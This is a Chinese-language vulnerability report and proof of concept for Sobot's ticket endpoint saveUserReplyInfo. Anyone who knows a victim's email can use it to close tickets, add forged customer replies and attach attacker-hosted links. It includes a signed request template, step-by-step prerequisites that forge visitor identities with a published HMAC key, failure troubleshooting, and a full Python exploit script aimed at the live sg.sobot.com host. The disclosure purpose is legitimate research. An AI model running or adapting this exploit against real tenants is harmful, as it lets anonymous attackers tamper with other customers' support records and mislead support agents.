# Sobot 工单 saveUserReplyInfo：uid↔ticketId 归属缺失 + 客户端可控 ticketStatus + fileStr 任意附件

## 结论
`POST /chat-web/leaveMsg/saveUserReplyInfo.action` 的访问控制只认表单里客户端自报的 `uid`，
**不校验该 uid 是否为 `param.ticketId` 的属主**；且 `param.ticketStatus` 由客户端直接决定，
服务端原样落库。任何能自签访客身份的人，只要知道一个 ticketId，就可以：
1. 把他人客服工单状态改成任意整数（静默关闭/篡改）；
2. 以客户口吻向他人工单线程追加回复；
3. 经 `fileStr` 在回复里挂任意 URL 的附件（读回 `fileFrom=2`）。

ticketId 可匿名按邮箱取，故「知道邮箱 → 改状态/注入回复/挂附件」为全匿名链路。

## 前置（全部可得）
1. 租户 `companyId`/`sysNum`、`deployId`：目标站客服嵌入 JS（sobot_pc.bundle.js / chat config）中搜索 `sobot`、`sysNum`、`companyId`、`deployId`。
2. 访客身份可自签：
   - `uid = MD5(sysNum + email)`（逐字一致，离线可算）
   - `visitorSign = HMAC-SHA256(key=<前端 bundle 的 hmacKey>, msg = path + "".join(str(params[k]) for k in sorted(params)))`
   - 本租户实测 hmacKey 为公开前端常量 `sobot*&^%$#@!`，签名不构成访问控制。
3. 目标 ticketId：二选一
   - 自控建单后取；
   - 匿名 `GET /chat-web/user/getUserTicketInfoList.action?partnerId=<邮箱>&sysNum=<租户>` 直接列出该邮箱全部工单与 ticketId（无需登录）。

## 请求模板
```
POST https://sg.sobot.com/chat-web/leaveMsg/saveUserReplyInfo.action
Content-Type: application/x-www-form-urlencoded

url=/ws-service/saveUserReplyInfo/4
uid=<uid_V>                                  ← 非属主，客户端自报
param={"ticketId":"<ticketId_W>","deployId":"<deployId>",
       "replyContent":"<唯一标记>","fileStr":"",
       "companyId":"<sysNum>","ticketStatus":-1}
companyId=<sysNum>
timestamp=<毫秒>
visitorSign=<HMAC-SHA256(hmacKey, path+排序顶层参数值)>
```
`url` 必须带 `/ws-service/saveUserReplyInfo/4` 网关前缀，漏掉即 404。
归属校验缺失时不会返回任何「无权操作」错误码。

## 判据
### 1) 状态改写
- 写入 → `HTTP 200 {"items":[],"retCode":"000000"}`。
- 以属主 W 身份回读：
```
GET /ws-service/getUserDealTicketInfoListForV7
    ?deployId=<deployId>&ticketId=<ticketId_W>&companyId=<sysNum>
    &uid=<uid_W>&partnerId=<email_W>
```
`data.ticketStatus` 等于写入值即成立。实测同一工单 `0 → -1 → 0`，另一工单 `0 → 5`，读回一致。
若值不变或返回非 `000000`，结论不成立。

### 2) 回复注入
回读 `data.replyList` 新增一条 `{"itemType":1,"replyContent":"<标记>",...}`，
`updateUserName` 被服务端回填为通用昵称。

### 3) 附件注入
`fileStr` 填攻击者托管的 URL（本环境已证明 `img-sg.sobot.com` 可匿名写入 txt），
回读 `replyList[].fileList=[{"fileName":...,"fileUrl":...,"fileFrom":2}]` 即成立。

## 边界（已证否）
- 同一 `param` 注入 `ticketTitle` / `ticketContent` / 删除类字段：无效果。
- `url` 参数不是通用转发开关。
- `replyContent` 会被服务端清洗（`<img onerror>`、`<svg onload>` 的 on* 属性被剥离），
  不要以 JS 执行为判据。

## 失败常见原因
- 漏 `url=/ws-service/saveUserReplyInfo/4` → 404 / 网关路由错。
- `timestamp` 用秒、签名参数排序或拼接口径错 → 签名校验失败。
- `companyId` 与 `sysNum` 不一致、`deployId` 非该租户 → retCode 非 000000。
- 工单已关闭/归档 → 写入被拒。
- 回读时用了非属主 uid + partnerId → replyList 为空 / 看不到字段变化，误判未写入。
- `ticketStatus` 传成字符串而非整数 → 落库异常。

## 影响
任意篡改/关闭客服工单、污染工单证据链、冒充客户回复误导坐席、向坐席投递攻击者托管的附件链接。
测试纪律：只用自控邮箱与自建工单；串行 ≥2.2~4s；不对真实用户 ticketId 发写请求。

## 参考实现（python3 + requests）
```python
import json, hashlib, hmac, time, requests

BASE   = "https://sg.sobot.com"
SYS    = "<sysNum>"          # = companyId
DEPLOY = "<deployId>"
KEY    = "sobot*&^%$#@!"     # 从该租户前端 bundle 取；其他租户可能不同

def uid_of(email: str) -> str:
    return hashlib.md5((SYS + email).encode()).hexdigest()

def sign(path: str, params: dict) -> str:
    msg = path + "".join(str(params[k]) for k in sorted(params))
    return hmac.new(KEY.encode(), msg.encode(), hashlib.sha256).hexdigest()

def post(path: str, fields: dict, uid: str):
    p = dict(fields)
    p.update(uid=uid, companyId=SYS, timestamp=str(int(time.time() * 1000)))
    p["visitorSign"] = sign(path, p)
    return requests.post(BASE + path, data=p, timeout=20)

def read_ticket(ticket_id: str, uid: str, email: str):
    return requests.get(BASE + "/ws-service/getUserDealTicketInfoListForV7",
                        params={"deployId": DEPLOY, "ticketId": ticket_id,
                                "companyId": SYS, "uid": uid, "partnerId": email},
                        timeout=20).json()

EMAIL_V, EMAIL_W = "<v@example.test>", "<w@example.test>"
UID_V, UID_W = uid_of(EMAIL_V), uid_of(EMAIL_W)
TICKET = "<ticketId_W>"
MARK = "mk" + str(int(time.time()))

# 1) 改写工单状态（ticketStatus 由客户端直接决定）
param = {"ticketId": TICKET, "deployId": DEPLOY,
         "replyContent": f"<b id=\"{MARK}\">MKR</b>",
         "fileStr": "", "companyId": SYS, "ticketStatus": -1}
r = post("/chat-web/leaveMsg/saveUserReplyInfo.action",
         {"url": "/ws-service/saveUserReplyInfo/4",
          "param": json.dumps(param, ensure_ascii=False)}, UID_V)
print(r.status_code, r.text)              # 期望 200 {"items":[],"retCode":"000000"}

# 2) 以属主身份回读：ticketStatus 应等于 -1
d = read_ticket(TICKET, UID_W, EMAIL_W)
print(d["data"]["ticketStatus"])          # 期望 -1

# 3) 附件注入
param["fileStr"] = "https://img-sg.sobot.com/<sysNum>/console/wsRes/ticket/<file>.txt"
param["replyContent"] = f"attach-{MARK}"
r = post("/chat-web/leaveMsg/saveUserReplyInfo.action",
         {"url": "/ws-service/saveUserReplyInfo/4",
          "param": json.dumps(param, ensure_ascii=False)}, UID_V)
print(r.status_code, r.text)              # 期望 200 retCode 000000
d = read_ticket(TICKET, UID_W, EMAIL_W)
hit = [x for x in d["data"]["replyList"] if x.get("replyContent", "").startswith("attach-")]
print(hit[0]["fileList"])                 # 期望 [{"fileName":..., "fileUrl":..., "fileFrom":2}]
```